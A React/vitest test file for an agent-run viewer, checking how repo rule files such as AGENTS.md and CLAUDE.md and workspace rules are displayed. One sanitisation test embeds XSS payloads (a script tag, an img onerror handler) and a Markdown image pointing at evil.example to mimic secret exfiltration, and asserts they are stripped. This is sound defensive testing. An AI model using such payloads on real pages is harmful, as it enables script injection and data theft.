import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { fireEvent, render, screen, within } from "@testing-library/react";
import type { ReactNode } from "react";
import { describe, expect, it } from "vitest";

import type { components } from "@/api/schema";

import type { WorkflowSpec } from "../graph/spec-graph";
import { runEvent } from "../testing";
import { buildTimeline } from "../timeline";
import type { RunEvent } from "../types";
import { stepEntries, stepRows } from "./step-entries";
import { StepInput } from "./step-input";
import { TurnsRail } from "./step-view";

type Ev = [string, RunEvent["payload"]?];

function agentStep(events: Ev[]) {
  return buildTimeline(
    events.map(([type, payload], i) => ({ ...runEvent(i + 1, type, payload), node_id: "w" })),
  ).steps[0]!;
}

const call = (id: string, name: string, args: Record<string, unknown>): Ev => [
  "tool_call",
  { call_id: id, name, arguments: args },
];
const result = (id: string): Ev => ["tool_result", { call_id: id, output: "ok", is_error: false }];

/** The work block of the only turn, opened. */
function openWork() {
  fireEvent.click(within(screen.getByTestId("work-block")).getAllByRole("button")[0]!);
}

describe("Activity: repo rules", () => {
  it("names the root files and the workspace rules at the start of the turn", () => {
    const step = agentStep([
      [
        "node_started",
        {
          rule_files: [{ path: "AGENTS.md", chars: 120, cut: false }],
          workspace_rules: true,
        },
      ],
      call("c1", "repo.read_file", { path: "a" }),
      result("c1"),
      ["message", { text: "Done." }],
      ["node_completed"],
    ]);
    render(<TurnsRail step={step} />);
    const note = screen.getByTestId("rules-note");
    expect(note.textContent).toContain("Repo rules");
    expect(note.textContent).toContain("AGENTS.md");
    expect(note.textContent).toContain("Workspace rules");
    expect(note.textContent).not.toContain("cut");
  });

  it("says a root file was cut", () => {
    const step = agentStep([
      ["node_started", { rule_files: [{ path: "CLAUDE.md", chars: 30000, cut: true }] }],
      ["message", { text: "Done." }],
      ["node_completed"],
    ]);
    render(<TurnsRail step={step} />);
    const note = screen.getByTestId("rules-note");
    expect(note.textContent).toContain("CLAUDE.md");
    expect(note.textContent).toContain("cut");
    expect(note.textContent).not.toContain("Workspace rules");
  });

  it("shows nothing for a step that was told no rules", () => {
    const step = agentStep([["node_started"], ["message", { text: "Done." }], ["node_completed"]]);
    render(<TurnsRail step={step} />);
    expect(screen.queryByTestId("rules-note")).toBeNull();
  });

  it("puts a folder file under the call it came with, found by call id", () => {
    const step = agentStep([
      ["node_started"],
      call("c1", "repo.read_file", { path: "packages/app/a.ts" }),
      call("c2", "repo.read_file", { path: "packages/app/b.ts" }),
      [
        "rule_file_loaded",
        { path: "packages/app/AGENTS.md", chars: 90, cut: false, call_id: "c1" },
      ],
      result("c1"),
      result("c2"),
      ["message", { text: "Done." }],
      ["node_completed"],
    ]);
    render(<TurnsRail step={step} />);
    openWork();
    const lines = screen.getAllByTestId("rule-file-loaded");
    expect(lines).toHaveLength(1);
    expect(lines[0]!.textContent).toContain("packages/app/AGENTS.md");
    expect(lines[0]!.textContent).not.toContain("cut");
    expect(lines[0]!.textContent).not.toContain("not loaded");
    // It follows the first call's line, not the second's.
    const calls = screen.getAllByTestId("tool-call");
    expect(within(calls[0]!).getByTestId("rule-file-loaded")).toBeTruthy();
    expect(within(calls[1]!).queryByTestId("rule-file-loaded")).toBeNull();
  });

  it("without a call id, goes under the node's latest call, and says cut", () => {
    const step = agentStep([
      ["node_started"],
      call("c1", "repo.list_files", { path: "." }),
      call("c2", "repo.read_file", { path: "web/x.ts" }),
      ["rule_file_loaded", { path: "web/AGENTS.md", chars: 8000, cut: true }],
      ["message", { text: "Done." }],
      ["node_completed"],
    ]);
    render(<TurnsRail step={step} />);
    openWork();
    const calls = screen.getAllByTestId("tool-call");
    const line = within(calls[1]!).getByTestId("rule-file-loaded");
    expect(line.textContent).toContain("web/AGENTS.md");
    expect(line.textContent).toContain("cut");
  });

  it("says a file was named but not loaded when the rules budget was spent", () => {
    const step = agentStep([
      ["node_started"],
      call("c1", "repo.read_file", { path: "deep/x.ts" }),
      [
        "rule_file_loaded",
        { path: "deep/AGENTS.md", chars: 0, cut: false, budget_spent: true, call_id: "c1" },
      ],
      result("c1"),
      ["message", { text: "Done." }],
      ["node_completed"],
    ]);
    render(<TurnsRail step={step} />);
    openWork();
    expect(screen.getByTestId("rule-file-loaded").textContent).toContain("not loaded");
  });
});

const SPEC: WorkflowSpec = {
  spec_version: "0",
  id: "wf",
  name: "Workflow",
  root: { type: "agent", id: "w", role: "Writer", instructions: "Go." },
};

function inputFor(rules: components["schemas"]["RuleFilesOut"] | null) {
  const events = [{ ...runEvent(1, "node_started"), node_id: "w" }];
  const entries = stepEntries(buildTimeline(events).steps);
  const [row] = stepRows(entries);
  const client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  const wrap = (node: ReactNode) => (
    <QueryClientProvider client={client}>{node}</QueryClientProvider>
  );
  return render(
    wrap(
      <StepInput
        runId="run-1"
        row={row!}
        spec={SPEC}
        runInput={null}
        first={false}
        runContext={{ repoUrl: null, request: null, issue: null, rules }}
      />,
    ),
  );
}

describe("Input tab: the Rules block", () => {
  it("shows the workspace rules as text, the root file as sanitised Markdown and the folder files by path", () => {
    const { container } = inputFor({
      workspace: "Write in <b>British</b> English.",
      root: {
        path: "AGENTS.md",
        chars: 200,
        cut: false,
        text:
          "# Rules\n\nUse **pnpm**.\n\n<script>alert(1)</script><img src=x onerror=alert(2)>\n\n" +
          "![x](https://evil.example/?q=secret)",
      },
      folders: [{ path: "packages/app/AGENTS.md", chars: 50, cut: true }],
      truncated: true,
    });
    const block = screen.getByTestId("run-context-rules");
    expect(screen.getByRole("heading", { name: "Run context" })).toBeTruthy();
    expect(within(block).getByTestId("run-context-workspace-rules").textContent).toBe(
      "Write in <b>British</b> English.",
    );
    const root = within(block).getByTestId("run-context-root-rules");
    expect(within(root).getByRole("heading", { name: "Rules" })).toBeTruthy();
    expect(within(root).getByText("pnpm").tagName).toBe("STRONG");
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
    expect(root.textContent).not.toContain("alert(1)");
    const folders = within(block).getByTestId("run-context-folder-rules");
    expect(folders.textContent).toContain("packages/app/AGENTS.md");
    expect(folders.textContent).toContain("cut");
    expect(block.textContent).toContain("more than are listed");
  });

  it("says when the root file was cut", () => {
    inputFor({
      workspace: null,
      root: { path: "CLAUDE.md", chars: 8000, cut: true, text: "Be brief." },
      folders: [],
      truncated: false,
    });
    const block = screen.getByTestId("run-context-rules");
    expect(block.textContent).toContain("CLAUDE.md");
    expect(block.textContent).toContain("cut");
    expect(screen.queryByTestId("run-context-workspace-rules")).toBeNull();
  });

  it.each([
    ["no rule files", null],
    ["nothing in them", { workspace: null, root: null, folders: [], truncated: false }],
    ["blank workspace rules", { workspace: "  \n", root: null, folders: [], truncated: false }],
  ])("shows nothing for %s", (_name, rules) => {
    inputFor(rules);
    expect(screen.queryByTestId("run-context-rules")).toBeNull();
  });
});
